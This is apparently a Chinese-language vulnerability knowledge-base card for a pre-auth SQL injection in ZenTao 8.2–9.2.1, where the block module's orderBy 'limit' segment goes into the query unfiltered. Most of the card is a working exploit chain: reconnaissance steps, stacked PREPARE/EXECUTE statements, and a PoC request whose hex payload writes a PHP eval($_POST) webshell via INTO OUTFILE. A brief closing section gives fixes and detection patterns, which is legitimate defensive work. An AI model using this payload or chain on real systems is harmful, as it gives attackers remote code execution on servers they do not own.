---
id: web-generic-sqli-zentao-block-orderby-limit-into-outfile-webshell
title: 禅道 8.2-9.2.1 block orderBy 的 limit 段未过滤 SQL 注入：堆叠语句 INTO OUTFILE 写 webshell
type: scenario
domain: web
path: web/generic/sqli
technique: zentao-block-orderby-limit-stacked-into-outfile
tags:
- php
- zentao
- sqli
- order-by
- limit
- stacked-query
- into-outfile
- webshell
cve: []
severity: critical
confidence: high
affected_versions: 禅道开源版 8.2-9.2.1
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V955
  verified_at: '2026-11-18T05:51:17+08:00'
  notes: 已对照原文4.1/图15-25核对：路由m=block&f=main&mode=getblockdata、base64(JSON)参数、printCaseBlock openedbyme分支orderBy(->params->orderBy)、DAO orderBy以stripos('limit')分段只正则校验前段、join后直接拼接，均与截图一致。修正：原卡所述'调试截图hex=eval一句话'有误——由图23/25变量面板解码，截图hex以 select '<?php @error_reporting(0); session_start(); 开头（更长webshell，面板截断），且原hex内嵌单引号在单引号SQL串中会语法错误；已把PoC hex改为合法的双引号变体 select '<?php eval($_POST["code"]);?>' into outfile '/tmp/z.php' 并更新说明。affected_versions按原文表格/4.1.3标为禅道开源版8.2-9.2.1。未实际复现。
url: /docs/web/generic/sqli/web-generic-sqli-zentao-block-orderby-limit-into-outfile-webshell/
draft: false
kb_aliases:
- 禅道前台 SQL 注入
- ZenTao 8.2-9.2.1 getshell
- getblockdata orderBy 注入
- printCaseBlock SQL 注入
- limit 拼接注入
- 禅道前台 Getshell
---

## 一句话结论

禅道 8.2-9.2.1 的 block 模块 `main`/`getblockdata` 在 `printCaseBlock()` 中把请求 JSON 的 `orderBy` 传给 DAO 的 `orderBy()`；后者以字符串中的 `limit` 为界，只对 `limit` 前面的部分做正则校验，`limit` 之后的整段被原样拼进 SQL。攻击者在 `orderBy` 中注入 `limit 1;SET @SQL=0x...;PREPARE...;EXECUTE...;-- -` 即可执行堆叠语句，借助 `INTO OUTFILE` 把 PHP 代码写入可访问路径，形成前台未授权 SQL 注入到 webshell 的完整链（需 MySQL 具备写文件权限）。

## 原理

- **入口与参数**：`index.php?m=block&f=main&mode=getblockdata&blockid=case&param=<base64(JSON)>`。block 控制器构造函数要求请求带同源 `Referer`（`http_referer` 以站点 URL 开头，或 session 中已有 blockModule），否则 `checkKey()` 拦截；满足后 `main` 根据 `blockid=case` 生成 `printCaseBlock` 并处理 base64 解码后的 JSON 参数。
- **可控 sink**：`printCaseBlock()` 的 `openedbyme` 分支执行 `...->orderBy($this->params->orderBy)->beginIF($this->viewType != 'json')->limit($this->params->num)->fi()`；`orderBy` 与 `num` 均来自攻击者 JSON。
- **为什么注入成立**：DAO 的 `orderBy($order)` 中：
  ```php
  $pos    = stripos($order, 'limit');
  $orders = $pos ? substr($order, 0, $pos) : $order;
  $limit  = $pos ? substr($order, $pos) : '';
  ...
  if (!preg_match('/^...$/', $orders)) die('Order is bad request...');
  ...
  $order = join(',', $orders) . ' ' . $limit;
  $this->sql .= ' ' . DAO::ORDERBY . " $order";
  ```
  正则只校验 `limit` 之前的部分；`limit` 及之后的内容不做任何过滤就拼进 SQL。把 `orderBy` 设为 `order limit 1;SET @SQL=0x<hex>;PREPARE pord FROM @SQL;EXECUTE pord;-- -`，`limit 1;` 结束原查询，随后执行堆叠的预处理语句。
- **写 shell**：hex 字符串是完整 SQL 语句的十六进制，调试截图中的载荷以 `select '<?php @error_reporting(0); session_start(); ...` 开头（截图被调试器面板截断，后续为 PHP webshell 代码）；`PREPARE...EXECUTE` 执行后由 MySQL 写入 PHP 文件。注意 SQL 语句外层是单引号字符串，内嵌 PHP 代码里应使用双引号或转义单引号，否则 SQL 语法错误。实际利用需 `FILE` 权限、`secure_file_priv` 允许目标目录、且路径可被 Web 访问（可先触发错误页泄露站点物理路径）。
- **前置信息**：访问 `/zentao/index.php?mode=getconfig` 可获取版本信息；不存在的路径可回显文件存放路径。

## 触发条件

- 目标为禅道开源版 8.2-9.2.1，block 模块可访问。
- 请求带同源 `Referer`（或已存在 blockModule 会话），能通过 block 控制器构造函数的检查。
- MySQL 账号具备 `FILE` 权限且 `secure_file_priv` 允许写入目标目录，目标目录可被 Web 访问。
- 注入点经过复杂 SQL 场景仍能堆叠执行（PDO/mysql 驱动允许 stacked queries）。

## 利用步骤

1. 访问 `/zentao/index.php?mode=getconfig` 确认版本；随便访问不存在的路径，从报错中获取站点物理路径。
2. 构造写 shell 的 SQL（如 `select '<?php eval($_POST["code"]);?>' into outfile '<web 可写路径>/z.php'`），转成十六进制。
3. 组装 JSON：`{"orderBy":"order limit 1;SET @SQL=0x<hex>;PREPARE pord FROM @SQL;EXECUTE pord;-- -","num":"1,1","type":"openedbyme"}`，整体 base64。
4. 携带同源 `Referer` 请求 `index.php?m=block&f=main&mode=getblockdata&blockid=case&param=<base64>`。
5. 访问写入的 PHP 文件，用 `code` 参数执行命令验证；随后删除 webshell。

## PoC

```http
GET /zentao/index.php?m=block&f=main&mode=getblockdata&blockid=case&param=<base64(JSON)> HTTP/1.1
Host: <target>
Referer: http://<target>/zentao/index.php
```

```json
{
  "orderBy": "order limit 1;SET @SQL=0x73656c65637420273c3f706870206576616c28245f504f53545b22636f6465225d293b3f3e2720696e746f206f757466696c6520272f746d702f7a2e70687027;PREPARE pord FROM @SQL;EXECUTE pord;-- -",
  "num": "1,1",
  "type": "openedbyme"
}
```

其中 hex 解码为：`select '<?php eval($_POST["code"]);?>' into outfile '/tmp/z.php'`（构造示例；原文调试截图的 hex 实际是一段以 `@error_reporting(0); session_start();` 开头的更长 webshell 代码，被调试器面板截断。示例路径实际改为 Web 可写且可访问的路径）。

## 变体与关联

- `num` 参数经 `limit()` 进入 SQL，同样是可控拼接点；不同 `blockid` 会走不同 `print*Block` 函数，可能存在同类 orderBy/limit 拼接。
- 若目标不允许堆叠语句或 `INTO OUTFILE` 被限制，可改为报错注入/盲注读取数据，但拿 shell 依赖文件写。
- 关联：禅道其它 SQL 注入点（search-words LIKE、router setversion）为不同入口，见 [[web-generic-sqli-zentao-search-words-against-like]]、[[web-generic-sqli-zentao-router-setversion-account-preath]]。
- 关联：同一产品的后台代码注入与文件包含链见 [[web-php-file-inclusion-zentao-getmodel-editor-save-getmethod-include-rce]]；管理员命令注入见 [[web-php-rce-zentao-repo-create-client-git-exec-cve-2020-7361]]。

## 检测与防御

- 修复：DAO 的 `orderBy()` 不能只校验 `limit` 前段；`limit` 必须是数字或严格的 `offset,count` 白名单，禁止拼接任意字符串；全站使用参数化查询。
- 加固：数据库账号移除 `FILE` 权限并设置 `secure_file_priv`；Web 目录禁止数据库写入；错误页关闭路径回显。
- 检测：`m=block&f=main&mode=getblockdata` 请求中 `param` 为 base64，JSON 内 `orderBy` 含 `limit`、`;`、`SET`、`PREPARE`、`OUTFILE`；MySQL 日志出现 `INTO OUTFILE` 或预处理语句；Web 目录新增 PHP 文件。
- 版本：升级到公告修复版本（9.2.1 之后）并复查 block 模块。
